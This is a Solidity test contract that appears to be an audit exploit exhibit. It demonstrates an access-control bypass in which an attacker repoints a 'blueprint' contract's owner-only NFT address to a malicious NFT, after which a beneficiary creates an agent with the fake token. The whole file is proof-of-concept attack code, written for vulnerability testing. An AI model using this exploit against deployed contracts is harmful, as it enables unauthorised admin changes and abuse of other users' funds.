// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA11CE);
        address beneficiary = address(0xB0B);
        _attacker(attacker);
        _attacker(beneficiary);

        // attacker deploys a malicious NFT contract and mints to beneficiary
        vm.startPrank(attacker);
        MockERC721 maliciousNFT = new MockERC721();
        maliciousNFT.mint(beneficiary, 1);
        vm.stopPrank();

        // attacker attempts to repoint the NFT contract (should be onlyOwner)
        bytes memory data = abi.encodeWithSelector(
            blueprint.setNFTContractAddress.selector, address(maliciousNFT)
        );
        bool ok = _bypass("attackerSetNFTContractAddress", address(blueprint), data);
        assertTrue(ok, "bypass failed: setNFTContractAddress is owner-only");

        // if it had succeeded, beneficiary could create an agent with the fake NFT
        vm.prank(beneficiary);
        blueprint.createAgentWithNFT(
            bytes32(uint256(1)), "proposal", address(0), "server", 1
        );
    }
}
